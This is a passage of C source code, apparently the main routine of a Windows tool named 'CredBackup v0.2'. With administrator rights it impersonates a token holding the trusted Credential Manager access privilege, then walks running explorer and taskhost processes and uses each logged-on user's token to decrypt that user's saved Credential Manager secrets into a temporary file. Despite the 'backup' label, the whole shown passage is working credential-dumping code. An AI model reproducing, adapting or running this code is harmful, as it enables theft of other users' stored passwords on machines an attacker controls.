		}

		print_("[+] CredBackup v0.2\n", 0);

		if (!isAdmin()) {
			print_("[-] Please run as Administrator.\n", 0);
			Status = ERROR_ACCESS_DENIED;
			break;
		}

		Status = FindCredmanToken(&hToken);
		if (Status != ERROR_SUCCESS || !hToken) {
			PrintError("[-] Failed to find SeTrustedCredManAccessPrivilege token: ", Status);
			break;
		}

		hSetToken = hToken;
		Status = NtSetInformationThread(NtCurrentThread(), ThreadImpersonationToken, &hSetToken, sizeof(HANDLE));
		if (Status != ERROR_SUCCESS) {
			PrintError("[-] Failed to impersonate token: ", Status);
			break;
		}
		bRevert = TRUE;

		Status = NtQuerySystemInformation(SystemProcessInformation, NULL, 0, &uLen);
		if (Status != STATUS_INFO_LENGTH_MISMATCH)
			break;
		uLen += 0x1000;

		pProcesses = MemAlloc(uLen);
		if (!pProcesses) {
			Status = GetLastError();
			break;
		}
		ProcBackup = pProcesses;

		Status = NtQuerySystemInformation(SystemProcessInformation, pProcesses, uLen, &uRetlen);
		if (Status != ERROR_SUCCESS)
			break;

		Status = QueryEnvironVariable(ws_SystemRoot, &lpSystemRoot, &cbSystemRoot);
		if (Status != ERROR_SUCCESS)
			break;

		lpCredsPath[0] = L'\0';
		swprintf_s(lpCredsPath, MAX_PATH * 2, L"%s%s%s%s%p%s", lpSystemRoot, FolderSeparator, ws_Temp, FolderSeparator, ImageBaseAddress(), ws_TempFileExtension);

		Impersonated = MemAlloc(sizeof(IMPERSONATED) * 512);
		if (!Impersonated) {
			Status = GetLastError();
			break;
		}
		memset(Impersonated, 0, sizeof(IMPERSONATED) * 512);

		print_("\n", 0);

		pCurrent = pProcesses;
		for (;;) {
			hProc = NULL; hUserToken = NULL; pToken = NULL; CurrentSID = NULL;
			do {
				if (!pCurrent->ImageName.Buffer)
					break;
				if (wcsncmp(pCurrent->ImageName.Buffer, ws_explorer, pCurrent->ImageName.Length / sizeof(WCHAR)) != 0 &&
					wcsncmp(pCurrent->ImageName.Buffer, ws_TaskHost, pCurrent->ImageName.Length / sizeof(WCHAR)) != 0 &&
					wcsncmp(pCurrent->ImageName.Buffer, ws_TaskHostEx, pCurrent->ImageName.Length / sizeof(WCHAR)) != 0 &&
					wcsncmp(pCurrent->ImageName.Buffer, ws_TaskHostW, pCurrent->ImageName.Length / sizeof(WCHAR)) != 0)
					break;

				clientID.UniqueProcess = (PVOID)pCurrent->ProcessId;
				clientID.UniqueThread = NULL;
				ObjectAttr.Length = sizeof(OBJECT_ATTRIBUTES);
				ObjectAttr.Attributes = 0;
				ObjectAttr.ObjectName = ObjectAttr.RootDirectory = ObjectAttr.SecurityDescriptor = ObjectAttr.SecurityQualityOfService = NULL;

				Status = NtOpenProcess(&hProc, PROCESS_QUERY_LIMITED_INFORMATION, &ObjectAttr, &clientID);
				if (Status != ERROR_SUCCESS)
					break;

				Status = NtOpenProcessToken(hProc, TOKEN_QUERY | TOKEN_DUPLICATE, &hUserToken);
				if (Status != NO_ERROR)
					break;

				Status = NtQueryInformationToken(hUserToken, TokenUser, NULL, 0, &uReturnLen);
				if (Status != STATUS_BUFFER_TOO_SMALL)
					break;
				pToken = MemAlloc(uReturnLen);
				if (!pToken) {
					Status = GetLastError();
					break;
				}
				Status = NtQueryInformationToken(hUserToken, TokenUser, pToken, uReturnLen, &uReturnLen);
				if (Status != NO_ERROR)
					break;

				if (!pConvertSidToStringSidA(pToken->User.Sid, &CurrentSID)) {
					Status = GetLastError();
					break;
				}

				bAllreadyImpersonated = FALSE;
				for (i = 0; i < dwLastSid; i++) {
					if (Impersonated[i].SID && strcmp(Impersonated[i].SID, CurrentSID) == 0) {
						bAllreadyImpersonated = TRUE;
						break;
					}
				}
				if (bAllreadyImpersonated)
					break;

				if (dwLastSid < 512) {
					Impersonated[dwLastSid].SID = CurrentSID;
					Impersonated[dwLastSid].SidSize = (unsigned int)strlen(CurrentSID);
					dwLastSid += 1;
					CurrentSID = NULL; /* ownership transferred */
				}

				cbUserName = UNLEN;
				cbDomainName = DNLEN;
				if (!pLookupAccountSidA(NULL, pToken->User.Sid, lpUser, &cbUserName, lpDomainName, &cbDomainName, &snu)) {
					Status = GetLastError();
					break;
				}

				print_("#####################\n", 0);
				print_("[+] User: ", 0);
				print_(lpDomainName, cbDomainName);
				print_("\\", 1);
				print_(lpUser, cbUserName);
				print_("\n\n", 0);

				{
					DWORD credCount = 0;
					NTSTATUS decStatus = DecryptCredManager(hUserToken, lpCredsPath, &credCount);
					if (decStatus != ERROR_SUCCESS) {
						if (decStatus == ERROR_NOT_FOUND) {
							dwChars = (DWORD)sprintf_s(lpErrorMessage, MAX_PATH, "[-] No credentials found (0x%08lX)\n", (unsigned long)decStatus);
							print_(lpErrorMessage, dwChars);
						} else {
							PrintError("[-] Error: ", decStatus);
						}
					} else {
						dwTotalCreds += credCount;
					}
				}
				print_("#####################\n\n", 0);
				Status = ERROR_SUCCESS;

			} while (FALSE);

			if (CurrentSID)
				LocalFree(CurrentSID);
			if (hProc)
				NtClose(hProc);
			if (hUserToken)
				NtClose(hUserToken);
			if (pToken)
				MemFree(pToken);

			if (pCurrent->NextEntryOffset == 0)
				break;
			pCurrent = (PSYSTEM_PROCESS_INFORMATION)((BYTE*)pCurrent + pCurrent->NextEntryOffset);
		}

		{
			CHAR summary[128];
			int n = sprintf_s(summary, sizeof(summary), "[+] Done. Users: %lu, Credentials: %lu\n", (unsigned long)dwLastSid, (unsigned long)dwTotalCreds);
			if (n > 0) print_(summary, (DWORD)n);
		}

		if (dwLastSid == 0)
			Status = ERROR_NOT_FOUND;
		else
			Status = ERROR_SUCCESS;

	} while (FALSE);

	if (bRevert) {
		hSetToken = NULL;
		NtSetInformationThread(NtCurrentThread(), ThreadImpersonationToken, &hSetToken, sizeof(HANDLE));
	}

	if (Impersonated) {
		for (i = 0; i < dwLastSid; i++) {
			if (Impersonated[i].SID)
				LocalFree(Impersonated[i].SID);
		}
		MemFree(Impersonated);
	}

	if (lpSystemRoot)
		MemFree(lpSystemRoot);
	if (ProcBackup)
		MemFree(ProcBackup);
	if (hToken)
		NtClose(hToken);

	if (Status != ERROR_SUCCESS)
		PrintError("[-] Error: ", Status);

	if (hFile)
		NtClose(hFile);

	return Status;
}
